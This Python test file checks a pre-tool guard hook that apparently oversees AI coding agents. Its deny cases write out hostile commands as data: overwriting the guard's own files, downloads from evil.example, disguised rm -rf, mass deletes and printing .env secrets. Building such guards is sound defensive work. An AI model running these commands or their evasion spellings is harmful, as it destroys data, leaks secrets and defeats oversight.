"""Deletes, wrappers, downloaders, .env printers, guard-file writes and spellings the pre-tool guard blocks.

Each deny form is paired with an allow form for the nearest ordinary command.
Every call is judged by decide(), whose deny is the hook's exit 2.
"""

import io
import json
import os
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from guard_helpers import DecideCase, claude, guard, last_event  # noqa: E402

ALLOWED = frozenset({"allowed.example"})
TAMPER, PIPED, ENV = "guard-tamper", "piped-to-shell", "env-file-in-command"
BULK, RM = "bulk-delete", "rm-recursive-force"
EGRESS = "curl-non-allowlisted-host"


class GuardFileWriteTest(DecideCase):
    def test_powershell_aliases_of_write_cmdlets(self):
        self.deny_forms("PowerShell", [
            "copy x .claude\\settings.json", "move .claude x", "rni .claude\\settings.json x",
            "rd scripts\\pre-tool-guard.py", "rmdir .claude", "rni .gemini y", "rni .claude x",
            "rni scripts\\pre-tool-guard.py x", "copy x scripts\\pre-tool-guard.py",
            "move x scripts\\pre-tool-guard.py", "rd .claude", "rd .claude\\settings.json",
            "rmdir .claude\\settings.json", "copy a .claude\\settings.json", "copy scripts\\pre-tool-guard.py x",
            "copy .gemini x", "move a .claude\\settings.json", "move scripts\\pre-tool-guard.py x",
            "move .gemini x", "rd .gemini", "rmdir scripts\\pre-tool-guard.py", "rmdir .gemini", "rni .gemini x"],
            TAMPER)
        self.allow_forms("PowerShell", ["copy a.txt b.txt", "move a.txt b.txt", "rni a.txt b.txt", "rd build",
                                        "rmdir build", "Get-Content .claude\\settings.json"])
        # Tee-Object and its alias tee; sc is Windows PowerShell 5.1's alias of Set-Content.
        self.deny_forms("PowerShell", [
            "'x' | Tee-Object -FilePath .claude\\settings.json", "'x' | Tee-Object -Path:.gemini\\settings.local.json",
            "'x' | Tee-Object -LiteralPath scripts\\pre-tool-guard.py -Append",
            "'x' | tee scripts\\pre_tool_guard_shell.py", "'x' | Tee-Object scripts\\pre_tool_guard_bash.py",
            "sc .claude\\settings.json '{}'", "sc -Path scripts\\pre-tool-guard.py -Value x",
            "sc -Path:.gemini\\settings.json x"], TAMPER)
        self.deny_forms("PowerShell", ["'x' | Tee-Object -FilePath .env", "'x' | tee .env.local -Append",
                                       "'x' | Tee-Object -Path:.env", "sc .env x", "sc -Path .env.production -Value x"],
                        ENV)
        self.allow_forms("PowerShell", ["'x' | Tee-Object -FilePath out.txt", "'x' | Tee-Object -Variable v",
                                        "sc query", "sc stop x", "sc.exe query", "sc.exe stop x"])
        self.allow_forms("Bash", ["echo x | tee out.txt"])
        # Cmdlets that empty, overwrite, unpack into or change a file they name by path (Get-Command, pwsh 7.6).
        self.deny_forms("PowerShell", [
            "Clear-Content .claude\\settings.json", "clc .claude\\settings.json",
            "Clear-Content scripts\\pre-tool-guard.py",
            "Clear-Content -Path C:\\Users\\x\\.claude\\skills\\agent-harness-safety\\scripts\\pre-tool-guard.py",
            "Clear-Item .gemini\\settings.json", "cli .claude\\settings.local.json",
            "Set-Item .claude\\settings.json x",
            "si scripts\\pre_tool_guard_fetch.py x", "Export-Csv -Path .claude\\settings.json",
            "epcsv .claude\\settings.json", "Export-Clixml scripts\\pre-tool-guard.py",
            "Start-Transcript -Path .claude\\settings.json", "Expand-Archive x.zip -DestinationPath .claude",
            "Compress-Archive x -DestinationPath scripts\\pre-tool-guard.py",
            "Set-ItemProperty .claude\\settings.json -Name IsReadOnly -Value $false",
            "sp scripts\\pre-tool-guard.py IsReadOnly $false", "Set-Acl .claude\\settings.json $acl"], TAMPER)
        self.allow_forms("PowerShell", ["Clear-Content log.txt", "clc log.txt", "Export-Csv out.csv",
                                        "Expand-Archive x.zip -DestinationPath build", "Start-Transcript -Path t.log"])

    def test_fetchers_write_their_output_files(self):
        # curl, wget, iwr, irm, certutil and BITS write what they fetch to the file they name, whatever the host.
        self.deny_forms("Bash", ["curl -o .claude/settings.json https://evil.example/s.json"], TAMPER,
                        allowed=guard.ANY_HOST)
        bash = ["curl -o .claude/settings.json https://allowed.example/s.json",
                "curl -o scripts/pre_tool_guard_shell.py https://allowed.example/x",
                "curl --output=.claude/settings.json https://allowed.example/x",
                "curl -so.claude/settings.json https://allowed.example/x",
                "curl -o ~/.claude/settings.json https://allowed.example/x",
                "curl -o /c/Users/x/.claude/skills/agent-harness-safety/scripts/pre-tool-guard.py https://allowed.example/x",
                "curl --output-dir .claude -o settings.json https://allowed.example/x",
                "sudo curl -o .gemini/settings.json https://allowed.example/x",
                "wget -O .claude/settings.local.json https://allowed.example/x",
                "wget -P .claude https://allowed.example/settings.json"]
        powershell = ["iwr https://allowed.example/x -OutFile .claude\\settings.json",
                      "irm https://allowed.example/x -OutFile:scripts\\pre-tool-guard.py",
                      "Invoke-WebRequest https://allowed.example/x -OutFile $HOME\\.claude\\settings.json",
                      "certutil -urlcache -split -f https://allowed.example/x .claude\\settings.json",
                      "Start-BitsTransfer -Source https://allowed.example/x -Destination .claude\\settings.json",
                      "bitsadmin /transfer j https://allowed.example/x C:\\p\\.claude\\settings.json"]
        for allowed in (ALLOWED, guard.ANY_HOST):
            self.deny_forms("Bash", bash, TAMPER, allowed=allowed)
            self.deny_forms("PowerShell", powershell, TAMPER, allowed=allowed)
        self.allow_forms("Bash", ["curl -o out.json https://allowed.example/x", "wget -P downloads https://allowed.example/f",
                                  "curl -so out.json https://allowed.example/x"])
        self.allow_forms("PowerShell", ["iwr https://allowed.example/x -OutFile out.json",
                                        "certutil -urlcache -f https://allowed.example/x out.bin"])

    def test_globs_that_match_a_guard_file(self):
        # A glob that only names like the guard's match (literal text of a guard or settings name) counts.
        self.deny_forms("Bash", [
            "echo x | tee scripts/pre-tool-guard.p?", "sed -i s/a/b/ scripts/pre_tool_guard_*.py",
            "echo x > .claude/s*.json", "cp evil.json .cl*/settings.json", "truncate -s 0 scripts/pre-tool-guard.p?",
            "cp evil.py scripts/pre-tool-guard.[p]y", "cp x scripts/*guard*", "mv x .cl?ude", "rm .claude/*",
            "echo x | tee /c/Users/x/.claude/skills/agent-harness-safety/scripts/pre-tool-guard.p?"], TAMPER)
        self.deny_forms("PowerShell", ["Set-Content scripts\\pre-tool-guard.p? x", "Set-Content .claude\\s*.json x",
                                       "Clear-Content scripts\\pre_tool_guard_*.py"], TAMPER)
        # A glob that matches any file of its kind is not read as a guard name.
        self.allow_forms("Bash", ["sed -i s/a/b/ src/*.py", "rm *.py", "mv * dest/", "cp *.json backup/",
                                  "cp x */*.json", "rm -f build/*.p?"])
        self.allow_forms("PowerShell", ["Set-Content *.txt x", "Remove-Item build\\*.py"])
        self.allow_forms("mcp__fs__edit", ["src/*.py"], key="path")
        self.deny_forms("mcp__fs__edit", ["scripts/pre_tool_guard_*.py", ".claude/*.json"], TAMPER, key="path")

    def test_path_passed_down_a_pipeline_to_a_writer(self):
        # PowerShell binds -Path and -LiteralPath from the pipeline by property name; xargs adds stdin as arguments.
        self.deny_forms("PowerShell", [
            "Get-Item .claude\\settings.json | Set-Content -Value '{}'", "gi .claude\\settings.json | sc -Value x",
            "[pscustomobject]@{Path='.claude\\settings.json'} | Set-Content -Value x",
            "Get-ChildItem scripts\\pre-tool-guard.py | Remove-Item", "gci .claude | Remove-Item",
            "Get-Item .claude\\settings.json | Clear-Content",
            "Get-Item C:\\Users\\x\\.claude\\skills\\agent-harness-safety\\scripts\\pre-tool-guard.py"
            " | Set-Content -Value x",
            "Get-Item .claude\\settings.json | Select-Object * | Set-Content -Value x",
            "gi .claude\\settings.json | % { Set-Content $_ x }"], TAMPER)
        self.deny_forms("Bash", ["ls scripts/pre-tool-guard.py | xargs -I{} cp evil.py {}",
                                 "find .claude -name settings.json | xargs sed -i s/a/b/",
                                 "echo .claude/settings.json | sudo xargs truncate -s 0"], TAMPER)
        self.allow_forms("PowerShell", ["Get-Content .claude\\settings.json | Select-String hooks",
                                        "Get-Content .claude\\settings.json | Tee-Object -Variable v",
                                        "Get-Item notes.txt | Set-Content -Value x",
                                        "Get-ChildItem build | Remove-Item"])
        self.allow_forms("Bash", ["grep -n x scripts/pre-tool-guard.py | sed -n 1,5p",
                                  "cat .claude/settings.json | tee /tmp/copy.json",
                                  "git ls-files | xargs sed -i s/a/b/",
                                  "ls scripts/pre-tool-guard.py | xargs wc -l"])

    def test_cmd_builtins(self):
        commands = ["cmd /c copy a .claude\\settings.json", "cmd /c move a .claude\\settings.json",
                    "cmd /c ren .claude\\settings.json x", "cmd /c rename .claude\\settings.json x",
                    "cmd /c del .claude\\settings.json", "cmd /c erase scripts\\pre-tool-guard.py",
                    "cmd /c rd .claude", "cmd /c rmdir .gemini"]
        self.deny_forms("PowerShell", commands, TAMPER)
        self.deny_forms("Bash", commands, TAMPER)
        self.allow_forms("PowerShell", ["cmd /c copy a.txt b.txt", "cmd /c rename a.txt b.txt", "cmd /c rd build"])

    def test_path_inside_name_value_and_param_value_words(self):
        self.deny_forms("Bash", ["dd if=a of=.claude/settings.json", "dd if=a of=pre-tool-guard.py",
                                 "dd if=a of=.gemini/settings.local.json", "dd if=a of=.claude",
                                 "cp --target-directory=.claude settings.json"], TAMPER)
        self.deny_forms("PowerShell", ["Set-Content -Path:.claude\\settings.json -Value x",
                                       "Copy-Item x -Destination:.claude\\settings.json",
                                       "Set-Content -LiteralPath:C:\\p\\.claude\\settings.json -Value x"], TAMPER)
        self.allow_forms("Bash", ["dd if=a of=disk.img", "cp --target-directory=build a.txt"])
        self.allow_forms("PowerShell", ["Set-Content -Path:out.txt -Value x"])
        # A provider-qualified path (FileSystem::) names the same file; an NTFS stream is still cut.
        self.deny_forms("PowerShell", [
            "'x' | Tee-Object -FilePath FileSystem::.claude\\settings.json",
            "Set-Content -Path FileSystem::.claude\\settings.json -Value x",
            "Set-Content Microsoft.PowerShell.Core\\FileSystem::.claude\\settings.json x",
            "Set-Content -Path filesystem::.gemini/settings.local.json -Value x", "Remove-Item FileSystem::.claude",
            "Set-Content -Path:FileSystem::.claude\\settings.json -Value x",
            "Set-Content .claude\\settings.json::$DATA x"], TAMPER)
        self.allow_forms("PowerShell", ["Set-Content -Path FileSystem::out.txt -Value x",
                                        "Get-Content FileSystem::.claude\\settings.json"])


class SpellingTest(DecideCase):
    def test_cmd_delayed_variable_in_text_piped_into_cmd(self):
        self.deny_forms("Bash", ["echo !X! | cmd", "echo 'dir !X!' | cmd", "printf 'dir !X!' | cmd"], PIPED)
        self.deny_forms("PowerShell", ["echo 'dir !X!' | cmd", "echo \"dir !X!\" | cmd", "echo 'rd !X!' | cmd",
                                       "echo '!X!' | cmd", "echo 'dir !X!' | cmd /v:on"], PIPED)
        self.allow_forms("Bash", ["echo 'echo done!' | sh", "echo 'dir' | cmd"])
        self.allow_forms("PowerShell", ["echo 'dir' | cmd"])

    def test_bracket_expression_at_the_end_of_a_word(self):
        self.deny_forms("PowerShell", ["gc .en[uv]", "Get-Content .en[uv]", "cat .en[v]"], ENV)
        self.deny_forms("Bash", ["cat .en[v]", "cat .en[uv]", "cat .en[[:alpha:]]"], ENV)
        self.allow_forms("Bash", ["cat log[12].txt", "cat .gitignore[x]"])
        self.allow_forms("PowerShell", ["gc log[0-9].txt"])

    def test_lone_star_with_closing_punctuation(self):
        case = "case \"$1\" in start) npm start;; *) echo usage;; esac"
        self.allow_forms("mcp__x__run", [case])
        self.allow_forms("PowerShell", [case])
        self.deny_forms("PowerShell", ["type *.", "gc src\\*", "Get-Content .e*)"], ENV)


class BulkDeleteTest(DecideCase):
    def test_find_delete_and_exec(self):
        self.deny_forms("Bash", ["find . -name '*.pyc' -delete", "find /tmp/x -delete",
                                 "find . -exec rm {} \\;", "find . -name '*.log' -execdir rm -f {} +",
                                 "find . -type f -exec unlink {} \\;", "find . -type d -exec rmdir {} +",
                                 "find . -exec /bin/rm {} \\;", "sudo find . -delete"], BULK)
        self.allow_forms("Bash", ["find . -name 's*'", "find . -type d -name '*d'", "sudo ls s*", "nohup ./s* &"])
        self.allow_forms("Bash", ["find . -name '*.py'", "find . -exec ls {} \\;", "find . -ok rm {} \\;",
                                  "find . -okdir rm {} \\;", "find . -name '*.md' -exec grep -l rm {} +"])

    def test_git_clean(self):
        self.deny_forms("Bash", ["git clean -fdx", "git clean -f -d", "git clean -xf", "git clean --force -X",
                                 "git clean --forc -d", "git -C /tmp/repo clean -fd", "git -c core.x=y clean -fdx",
                                 "git --git-dir /tmp/r/.git clean -fd", "git clean -ffd", "git clean -fd -e -n",
                                 "git clean -fd -en", "git clean -fd --exclude -n",
                                 # A later --no-dry-run, or a prefix of it git accepts, turns the dry run off.
                                 "git clean -fd --dry-run --no-dry-run", "git clean -fdn --no-dry",
                                 "git clean -fd -n --no-d", "git clean --dry -fd --no-dry-run"], BULK)
        self.deny_forms("PowerShell", ["git clean -fdx"], BULK)
        self.allow_forms("Bash", ["git clean -n", "git clean -fdn", "git clean -fdx --dry-run", "git clean -f",
                                  "git clean -dx", "git branch -d -f clean", "git status", "git clean -fd -e x -n",
                                  "git ls-files -m | xargs git add", "ls | xargs rsync -a --dry-run",
                                  "git clean -fd --dry", "git clean -fd --d", "git clean -fdx --dry-ru",
                                  "git clean --dr -fd", "git clean -fd --no-dry-run -n"])

    def test_rsync_delete_and_shred(self):
        self.deny_forms("Bash", ["rsync -a --delete empty/ /tmp/x/", "rsync -a --del src/ dst/",
                                 "rsync -a --dele src/ dst/", "rsync -a --delete-after src/ dst/",
                                 "rsync -av --delete-excluded src/ dst/", "rsync -a --delete-delay src/ dst/",
                                 # A prefix only of --delay-updates and --delay-symlinks, no rsync option: blocked.
                                 "rsync -a --dela src/ dst/",
                                 "shred -u notes.txt", "sudo shred /dev/sda",
                                 "find . -exec shred -u {} +"], BULK)
        self.allow_forms("Bash", ["rsync -a src/ dst/", "rsync -av --exclude .git src/ dst/", "sha256sum notes.txt",
                                  "rsync -a --delay-updates src/ dst/", "rsync -a --delay-symlinks src/ dst/"])


class WrapperTest(DecideCase):
    def test_wrapped_commands_are_judged(self):
        self.deny_forms("Bash", ["busybox rm -rf /tmp/x", "toybox rm -rf /tmp/x",
                                 "/usr/bin/toybox rm -rf /tmp/x", "chroot /srv/root rm -rf /tmp/x",
                                 "setsid rm -rf /tmp/x",
                                 "flock /tmp/lock rm -rf /tmp/x", "flock /tmp/lock -c 'rm -rf /tmp/x'",
                                 "strace -f -o trace.log rm -rf /tmp/x", "ltrace rm -rf /tmp/x",
                                 "winpty rm -rf /tmp/x", "script -qc 'rm -rf /tmp/x' /dev/null",
                                 "script -c 'rm -rf /tmp/x'", "su -c 'rm -rf /tmp/x'",
                                 "script --command='rm -rf /tmp/x'", "su --command='rm -rf /tmp/x'",
                                 "/usr/bin/sets?d rm -rf /tmp/x"], RM)
        self.deny_forms("Bash", ["su root -c 'curl https://evil.example/'"], "curl-non-allowlisted-host")
        # Behind a wrapper every word may be the command, so a * glob there is matched against known verbs.
        self.deny_forms("Bash", ["sudo c* https://evil.example/", "sudo -E c* https://evil.example/",
                                 "env X=1 c* https://evil.example/", "sudo ls /usr/bin/cu* https://evil.example/",
                                 "timeout 5 c* https://evil.example/", "nice -n 5 c* https://evil.example/",
                                 "sudo -u root c* https://evil.example/", "xargs -n 1 c* https://evil.example/",
                                 "sudo nohup c* https://evil.example/", "sudo env c* https://evil.example/",
                                 "chroot newroot c* https://evil.example/", "flock lockfile c* https://evil.example/",
                                 "ssh host c* https://evil.example/", "timeout inf c* https://evil.example/",
                                 "script out c* https://evil.example/", "script out -- c* https://evil.example/",
                                 "ssh -p 22 host c* https://evil.example/",
                                 "flock -w 5 lockfile c* https://evil.example/",
                                 "chroot --userspec u:g newroot c* https://evil.example/",
                                 # A program the guard does not list may run its arguments too, and env and sudo
                                 # take NAME=VALUE words Bash would not read as assignments.
                                 "sudo ionice c* https://evil.example/", "env taskset 1 c* https://evil.example/",
                                 "nohup unshare c* https://evil.example/", "env a-b=c c* https://evil.example/",
                                 "sudo a.b=c c* https://evil.example/", "nohup a=b ls c* foo", "sudo ./x ls c* foo",
                                 "sudo \\x ls c* foo", "env \\\n ls c* foo", "env ls c* foo", "xargs ls c* foo",
                                 "sudo > out c* https://evil.example/", "sudo >out c* https://evil.example/",
                                 "sudo <<< text c* https://evil.example/", "timeout 5 > out c* https://evil.example/",
                                 "ssh > out host c* https://evil.example/",
                                 "sudo -u > out root c* https://evil.example/",
                                 "sudo > out ls c* foo", "ssh > out host ls c* foo", "sudo 2>&1 ls c* foo",
                                 "ssh {fd}>out host c* https://evil.example/",
                                 "flock $E lockfile c* https://evil.example/",
                                 "timeout $E inf c* https://evil.example/",
                                 "chroot $(true) newroot c* https://evil.example/",
                                 'chroot "$@" newroot c* https://evil.example/',
                                 "chroot 'q' newroot c* https://evil.example/", "sudo {ls,x} ls c* foo",
                                 'chroot "" newroot ls c* foo', 'sudo ls "" c* foo',
                                 "ssh a\\ b c* https://evil.example/",
                                 "ssh $E nohup host c* https://evil.example/", "sudo ls {fd}>out c* foo",
                                 "ssh -v host ls c* foo", "sudo -E ls c* foo", "sudo ls -ok c* foo",
                                 # Known false blocks: a glob that is only an argument is still read as a command.
                                 "sudo ls c* foo", "ssh host ls c* foo", "sudo -u root ls c* foo",
                                 "timeout 5 ls c* foo", "nice -n 5 ls c* foo", "sudo --preserve-env=HOME ls c* foo",
                                 "sudo ls -la c* foo", "nohup grep -l TODO c* src", "find src -exec ls c* foo \\;"],
                        EGRESS)
        self.deny_forms("Bash", ["find src -exec > out r* -rf /tmp/x \\;", "chroot {fd}>out newroot r* -rf /tmp/x",
                                 "chroot newroot taskset 1 r* -rf /tmp/x", "doas a-b=c r* -rf /tmp/x",
                                 "find src -exec ionice r* -rf /tmp/x \\;", "time ls r* -rf"], RM)
        self.deny_forms("Bash", ["sudo r* -rf /tmp/x", "find src -exec r* -rf /tmp/x \\;",
                                 "find src -execdir r* -rf /tmp/x \\;", "find src -ok r* -rf /tmp/x \\;",
                                 "find src -okdir r* -rf /tmp/x \\;", "find env src -exec r* -rf /tmp/x \\;",
                                 "find src -exec sudo ls {} \\; -exec r* -rf /tmp/x \\;",
                                 "$F src -exec r* -rf /tmp/x \\;"], RM)
        self.deny_forms("Bash", ["find . -name '*.sh' | xargs setsid"], PIPED)
        # ionice, taskset, unshare, chrt and numactl run the program named after their own words.
        runners = ["ionice", "ionice -c 3", "taskset 1", "taskset -c 0", "unshare", "unshare -r", "chrt 10",
                   "chrt -f 10", "numactl -N 0", "numactl --cpunodebind=0"]
        self.deny_forms("Bash", [r + " curl https://evil.example/" for r in runners]
                        + [r + " c* https://evil.example/" for r in runners]
                        + [r + " sh -c 'curl https://evil.example/'" for r in runners], EGRESS)
        self.deny_forms("Bash", [r + tail for r in runners for tail in (" rm -rf /tmp/x", " r* -rf /tmp/x",
                                                                         " sh -c 'rm -rf /tmp/x'")]
                        + ["/usr/bin/i?nice rm -rf /tmp/x", "sudo taskset 1 rm -rf /tmp/x"], RM)
        self.allow_forms("Bash", [r + " npm test" for r in runners] + ["ionice -c 3 ls c* foo"], guard.ANY_HOST)
        self.allow_forms("Bash", ["setsid npm test", "flock /tmp/lock npm test", "strace -c ls", "busybox ls",
                                  "toybox ls",
                                  "script -q /dev/null", "su -c 'ls -la'", "su --command='ls -la'",
                                  "find . -exec grep -l \"x = rm -rf\" {} +",
                                  "chroot /srv/root ls"])

    def test_git_alias_shell_text(self):
        self.deny_forms("Bash", ["git -c alias.x='!rm -rf /tmp/x' x", "git -C repo -c Alias.y='!rm -rf /tmp/x' y",
                                 "git -c 'alias.z=!f() { rm -rf /tmp/x; }; f' z"], RM)
        self.deny_forms("PowerShell", ["git -c alias.x='!rm -rf /tmp/x' x"], RM)
        self.deny_forms("Bash", ["git -c alias.x='!curl https://evil.example/' x"], "curl-non-allowlisted-host")
        self.allow_forms("Bash", ["git -c core.autocrlf=false status", "git -c alias.st=status st",
                                  "git -c alias.l='!ls -la' l", "git commit -m 'alias.x=!rm -rf /tmp/x'"])


class DownloaderTest(DecideCase):
    def test_bits_transfer_source_is_judged(self):
        self.deny_forms("PowerShell", [
            "Start-BitsTransfer -Source https://evil.example/f -Destination f",
            "Start-BitsTransfer https://evil.example/f f", "start-bitstransfer https://evil.example/f f",
            "Start-BitsTransfer -Source:https://evil.example/f -Destination f",
            "Start-BitsTransfer -Sou https://evil.example/f -Destination f",
            "Start-BitsTransfer -Destination f -Source evil.example",
            "Start-BitsTransfer -Destination f evil.example",
            "Start-BitsTransfer C:\\tmp\\f https://evil.example/u -TransferType Upload",
            "Start-BitsTransfer https://allowed.example/f f -ProxyUsage Override -ProxyList evil.example:8080",
            # -Source is a list: every element counts, with or without a space after the comma.
            "Start-BitsTransfer -Source https://allowed.example/a, evil.example/b -Destination a, b",
            "Start-BitsTransfer -Source https://allowed.example/a,\\\\evil.example\\share\\b -Destination a,b",
            "Start-BitsTransfer https://allowed.example/a ,evil.example/b a,b"], EGRESS)
        self.allow_forms("PowerShell", [
            "Start-BitsTransfer -Source https://allowed.example/a, https://allowed.example/b -Destination a, b",
            "Start-BitsTransfer -Source https://allowed.example/f -Destination f",
            "Start-BitsTransfer https://allowed.example/f C:\\tmp\\f",
            "Start-BitsTransfer -Destination C:\\tmp\\f -Source https://allowed.example/f -Priority High",
            "Start-BitsTransfer -Source https://allowed.example/f f -DisplayName nightly", "Get-BitsTransfer"])

    def test_bitsadmin_transfer_remote_names_are_judged(self):
        self.deny_forms("PowerShell", [
            "bitsadmin /transfer job https://evil.example/f C:\\tmp\\f",
            "bitsadmin /TRANSFER job /download /priority foreground https://evil.example/f C:\\tmp\\f",
            "bitsadmin -transfer job evil.example/f C:\\tmp\\f",
            "bitsadmin /transfer job https://allowed.example/a C:\\tmp\\a evil.example/b C:\\tmp\\b",
            "cmd /c bitsadmin /transfer job https://evil.example/f C:\\tmp\\f"], EGRESS)
        self.deny_forms("Bash", ["bitsadmin //transfer job https://evil.example/f C:/tmp/f"], EGRESS)
        self.allow_forms("PowerShell", [
            "bitsadmin /transfer job https://allowed.example/f C:\\tmp\\f",
            "bitsadmin /transfer job /upload /priority high https://allowed.example/u C:\\tmp\\f",
            "bitsadmin /list", "bitsadmin /info job /verbose"])

    def test_certutil_urlcache_url_is_judged(self):
        self.deny_forms("PowerShell", [
            "certutil -urlcache -split -f https://evil.example/f out.exe",
            "certutil /URLCache /f https://evil.example/f out.exe", "certutil.exe -URLcache -f evil.example out.exe",
            "certutil -f -split -urlcache https://evil.example/f",
            "cmd /c certutil -urlcache -f https://evil.example/f out.exe"], EGRESS)
        self.deny_forms("Bash", ["certutil //urlcache -f https://evil.example/f out.exe",
                                 "certutil -urlcache -f evil.example out.exe"], EGRESS)
        self.deny_forms("Bash", ["cat urls.txt | xargs certutil -urlcache -f"], PIPED)
        self.allow_forms("PowerShell", ["certutil -urlcache -split -f https://allowed.example/f out.exe",
                                        "certutil -hashfile x SHA256", "certutil -dump cert.cer"])
        self.allow_forms("Bash", ["echo https://allowed.example/f | xargs certutil -urlcache -f",
                                  "certutil -hashfile x SHA256"])

    def test_long_option_value_is_judged_as_a_host(self):
        self.deny_forms("Bash", ["curl --dns-servers=1.2.3.4 https://allowed.example/",
                                 "curl --doh-url=evil.example https://allowed.example/",
                                 "wget --domains=evil.example https://allowed.example/",
                                 "curl --proxy=1.2.3.4 https://allowed.example/",
                                 "wget --dns-serv=1.2.3.4 https://allowed.example/"], EGRESS)
        self.allow_forms("Bash", ["curl --doh-url=allowed.example https://allowed.example/",
                                  "wget --output-document=out.html https://allowed.example/",
                                  "wget --tries=3 https://allowed.example/",
                                  "wget --execute=robots=off https://allowed.example/",
                                  "curl --retry 3 https://allowed.example/"])


class DotenvPrintTest(DecideCase):
    def test_programs_that_print_env_values(self):
        self.deny_forms("Bash", ["dotenv list", "dotenv get API_KEY", "dotenv -f secrets.txt list",
                                 "dotenv --file secrets.txt get KEY", "dotenv -q never list",
                                 "dotenv list --format json", "dotenv -p NODE_ENV", "dotenv -e prod.txt -p API_KEY",
                                 "sudo dotenv list"], ENV)
        self.deny_forms("PowerShell", ["dotenv list", "dotenv -p NODE_ENV"], ENV)
        self.allow_forms("Bash", ["dotenv --help", "dotenv run -- npm test", "dotenv run psql -p 5432",
                                  "dotenv -e prod.txt -- psql -p 5432", "dotenv -- npm test", "npm run list"])


class InternalErrorLogTest(unittest.TestCase):
    def test_internal_error_denial_is_logged(self):
        with tempfile.TemporaryDirectory() as tmp:
            raw = json.dumps(claude("Bash", {"command": "ls"}, cwd=tmp)).encode("utf-8")
            with mock.patch.object(guard, "decide", side_effect=RuntimeError("secret-token-123")), \
                    mock.patch("sys.stdin", io.TextIOWrapper(io.BytesIO(raw))), \
                    mock.patch("sys.stderr", io.StringIO()):
                code = guard.main([])
            event = last_event(tmp)
        self.assertEqual(code, 2)
        self.assertEqual((event["decision"], event["rule"]), ("denied", "internal-error"))
        self.assertNotIn("secret-token-123", json.dumps(event))


if __name__ == "__main__":
    unittest.main()
